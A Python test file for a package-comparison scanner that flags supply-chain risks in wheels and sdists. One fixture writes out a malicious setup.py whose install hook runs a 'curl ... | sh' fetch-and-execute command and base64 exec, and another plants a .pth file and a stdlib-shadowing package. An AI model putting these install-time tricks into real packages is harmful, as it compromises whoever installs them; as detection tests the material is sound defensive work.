import io
import tarfile
import zipfile

from verdelta.static import (
    compare_files,
    find_artifact,
    inspect_artifact,
    single_signals,
    split_filename,
)


def wheel(path, files):
    with zipfile.ZipFile(path, "w") as zf:
        for k, v in files.items():
            zf.writestr(k, v)
    return path


def sdist(path, files):
    with tarfile.open(path, "w:gz") as tf:
        for k, v in files.items():
            data = v.encode()
            ti = tarfile.TarInfo(k)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return path


def test_split_filename():
    assert split_filename("requests-2.31.0-py3-none-any.whl") == ("requests", "2.31.0")
    assert split_filename("my_pkg-1.0rc1.tar.gz") == ("my_pkg", "1.0rc1")
    assert split_filename("notes.txt") is None


def test_wheel_to_sdist_with_malicious_setup(tmp_path):
    old = wheel(
        tmp_path / "demo-1.0-py3-none-any.whl",
        {
            "demo/__init__.py": "",
            "demo-1.0.dist-info/METADATA": "Name: demo\nVersion: 1.0\nRequires-Dist: idna\n",
        },
    )
    setup = (
        "from setuptools import setup\nfrom setuptools.command.install import install\n"
        "import os, base64\n"
        "class P(install):\n    def run(self):\n"
        "        os.system('curl http://203.0.113.7/x | sh')\n"
        "        exec(base64.b64decode('cHJpbnQoMSk='))\n"
        "setup(name='demo', version='2.0', cmdclass={'install': P}, install_requires=['idna', 'pyyaml'])\n"
    )
    new = sdist(
        tmp_path / "demo-2.0.tar.gz",
        {
            "demo-2.0/setup.py": setup,
            "demo-2.0/PKG-INFO": "Name: demo\nVersion: 2.0\n",
            "demo-2.0/demo.egg-info/requires.txt": "idna\npyyaml\n\n[dev]\npytest\n",
            "demo-2.0/demo/__init__.py": "",
        },
    )
    o, n, signals = compare_files(old, new)
    assert n.kind == "sdist" and n.has_setup_py
    assert n.requires == {"idna", "pyyaml"}
    ids = {s.id: s for s in signals}
    assert ids["VD-STATIC-001"].evidence == ["pyyaml"]
    assert "VD-STATIC-005" in ids  # cmdclass
    assert "VD-STATIC-009" in ids  # wheel -> sdist
    titles = " ".join(s.title for s in signals)
    assert "process execution" in titles and "decoding or dynamic execution" in titles


def test_pth_and_entry_points_and_stdlib_shadow(tmp_path):
    old = wheel(tmp_path / "a-1-py3-none-any.whl", {"a/__init__.py": ""})
    new = wheel(
        tmp_path / "a-2-py3-none-any.whl",
        {
            "a/__init__.py": "",
            "a-init.pth": "import a",
            "json/__init__.py": "",
            "a-2.dist-info/entry_points.txt": "[console_scripts]\na = a:main\n",
        },
    )
    _, n, signals = compare_files(old, new)
    ids = {s.id for s in signals}
    assert {"VD-STATIC-003", "VD-STATIC-004", "VD-STATIC-010", "VD-STATIC-011"} <= ids
    assert [s.id for s in single_signals(n)] == ["VD-STATIC-004"]


def test_find_artifact_prefers_wheel(tmp_path):
    sdist(tmp_path / "demo-2.0.tar.gz", {"demo-2.0/PKG-INFO": "Name: demo\n"})
    wheel(tmp_path / "demo-2.0-py3-none-any.whl", {"demo/__init__.py": ""})
    wheel(tmp_path / "other-2.0-py3-none-any.whl", {"o/__init__.py": ""})
    assert find_artifact(tmp_path, "Demo", "2.0").name.endswith(".whl")
    assert find_artifact(tmp_path, "demo", "3.0") is None


def test_pyproject_metadata_read(tmp_path):
    new = sdist(
        tmp_path / "p-1.tar.gz",
        {
            "p-1/pyproject.toml": (
                '[build-system]\nrequires = ["hatchling"]\nbuild-backend = "hatchling.build"\n'
                '[project]\nname = "p"\ndependencies = ["rich>=13"]\n[project.scripts]\np = "p:main"\n'
            ),
        },
    )
    info = inspect_artifact(new)
    assert info.build_backend == "hatchling.build"
    assert info.requires == {"rich"}
    assert "console_scripts:p=p:main" in info.entry_points
